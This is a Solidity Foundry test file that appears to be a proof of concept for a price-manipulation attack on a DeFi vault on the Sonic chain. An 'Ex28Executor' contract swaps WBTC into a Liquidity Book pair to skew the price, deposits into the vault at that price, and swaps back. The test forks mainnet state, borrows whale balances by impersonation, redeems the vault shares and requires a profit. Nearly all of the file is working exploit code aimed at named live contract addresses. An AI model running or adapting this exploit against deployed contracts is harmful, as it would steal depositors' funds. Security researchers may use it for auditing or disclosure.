// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

interface Vm { function createSelectFork(string calldata, uint256) external returns (uint256); function prank(address) external; function warp(uint256) external; }
interface IERC20 { function balanceOf(address) external view returns (uint256); function approve(address,uint256) external returns (bool); function transfer(address,uint256) external returns (bool); function transferFrom(address,address,uint256) external returns (bool); }
interface ILBPair { function getActiveId() external view returns (uint24); function swap(bool,address) external returns (bytes32); }
interface IVault is IERC20 {
    function deposit(uint256,uint256,uint256) external returns (uint256,uint256,uint256);
    function totalSupply() external view returns (uint256);
    function getCurrentRound() external view returns (uint256);
    function queueWithdrawal(uint256,address) external returns (uint256);
    function redeemQueuedWithdrawal(uint256,address) external returns (uint256,uint256);
}
interface IStrategy { function rebalance(uint24,uint24,uint24,uint24,uint256,uint256,bytes calldata) external; }
interface ILens { function getTokenPriceNative(address) external view returns (uint256); }

contract Ex28Executor {
    address constant VAULT = 0xfE072C9cAA8C01FFD21eC4534E6d07F42c6c036B;
    address constant WBTC  = 0x0555E30da8f98308EdB960aa94C0Db47230d2B9c;
    address constant USSD  = 0x000000000eCcFf26B795F73fb0A70d48da657fEf;
    address constant WS    = 0x039e2fB66102314Ce7b64Ce5Ce3E5183bc94aD38;
    address constant MP    = 0xf7eC55273d2Af90aCf56083B60de257D17DF15Ac;

    function attack(uint256 ussdAmount, uint256 wbtcSellSats, uint256 minShares) external returns (uint256 shares) {
        require(IERC20(USSD).transferFrom(msg.sender, address(this), ussdAmount), "ussd pull");
        require(IERC20(WBTC).transferFrom(msg.sender, address(this), wbtcSellSats), "wbtc pull");
        IERC20(WBTC).transfer(MP, wbtcSellSats);
        ILBPair(MP).swap(true, address(this));
        IERC20(USSD).approve(VAULT, ussdAmount);
        (shares,,) = IVault(VAULT).deposit(0, ussdAmount, minShares);
        uint256 wsBal = IERC20(WS).balanceOf(address(this));
        IERC20(WS).transfer(MP, wsBal);
        ILBPair(MP).swap(false, address(this));
        IERC20(WBTC).transfer(msg.sender, IERC20(WBTC).balanceOf(address(this)));
        IERC20(USSD).transfer(msg.sender, IERC20(USSD).balanceOf(address(this)));
        IERC20(VAULT).transfer(msg.sender, shares);
    }
}

contract Ex28HelperTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant VAULT = 0xfE072C9cAA8C01FFD21eC4534E6d07F42c6c036B;
    address constant STRAT = 0xA4bbA2e13b694b4001F9c27Fed821cad93B78194;
    address constant WBTC  = 0x0555E30da8f98308EdB960aa94C0Db47230d2B9c;
    address constant USSD  = 0x000000000eCcFf26B795F73fb0A70d48da657fEf;
    address constant WS    = 0x039e2fB66102314Ce7b64Ce5Ce3E5183bc94aD38;
    address constant LENS  = 0x189F3FAEE49F744b76dC0B2549a20146E836aa37;
    address constant OP    = 0x0F25e8280fB6a342c6bc54AF56d25c6e4ca0dAc0;
    event log_named_uint(string key, uint256 val);
    event log_named_int(string key, int256 val);

    function setUp() public { vm.createSelectFork("https://sonic-rpc.publicnode.com", 84435990); }

    function _setup(uint256 dep, uint256 wbtcAmt) internal {
        vm.prank(0x1fD4D6a6525ab9d43B399A144A7431698DA12B0b);
        IERC20(WBTC).transfer(address(this), wbtcAmt);
        uint256 need = dep;
        address[2] memory holders = [address(0x26c5899d8Cf2c948e828caEeB7EC299935997B92), address(0xeaD4f665D24055bBAE840ac652fFa15702927494)];
        for (uint256 i=0;i<2 && need>0;i++) {
            uint256 b = IERC20(USSD).balanceOf(holders[i]);
            uint256 take = b < need ? b : need;
            vm.prank(holders[i]); IERC20(USSD).transfer(address(this), take);
            need -= take;
        }
        require(need == 0, "ussd");
    }

    function test_helper_attack_and_immediate_queue() public {
        Ex28Executor ex = new Ex28Executor();
        uint256 dep = 20_000e18;
        uint256 wbtcAmt = 10_000;
        _setup(dep, wbtcAmt);
        ILens lens = ILens(LENS);
        uint256 p0 = lens.getTokenPriceNative(WBTC);
        uint256 u0 = lens.getTokenPriceNative(USSD);
        uint256 fair = p0 * 1e18 / u0;
        uint256 startVal = wbtcAmt * fair / 1e8 + dep;
        IERC20(WBTC).approve(address(ex), type(uint256).max);
        IERC20(USSD).approve(address(ex), type(uint256).max);
        uint256 shares = ex.attack(dep, 9_000, 0);
        emit log_named_uint("shares_to_user", shares);
        emit log_named_uint("activeId", ILBPair(0xf7eC55273d2Af90aCf56083B60de257D17DF15Ac).getActiveId());
        // immediate queue from user (fresh userDeposited)
        IVault v = IVault(VAULT);
        uint256 round = v.queueWithdrawal(shares, address(this));
        emit log_named_uint("queued_round", round);
        vm.warp(block.timestamp + 1 days);
        vm.prank(OP);
        IStrategy(STRAT).rebalance(0,0,0,0,0,0,"");
        (uint256 outX, uint256 outY) = v.redeemQueuedWithdrawal(round, address(this));
        emit log_named_uint("outX", outX);
        emit log_named_uint("outY", outY);
        uint256 endVal = IERC20(WBTC).balanceOf(address(this)) * fair / 1e8
            + IERC20(USSD).balanceOf(address(this))
            + IERC20(WS).balanceOf(address(this)) * u0 / 1e18;
        emit log_named_uint("startVal", startVal);
        emit log_named_uint("endVal", endVal);
        emit log_named_int("profitUssd", int256(endVal)-int256(startVal));
        require(endVal > startVal, "no profit");
    }
}
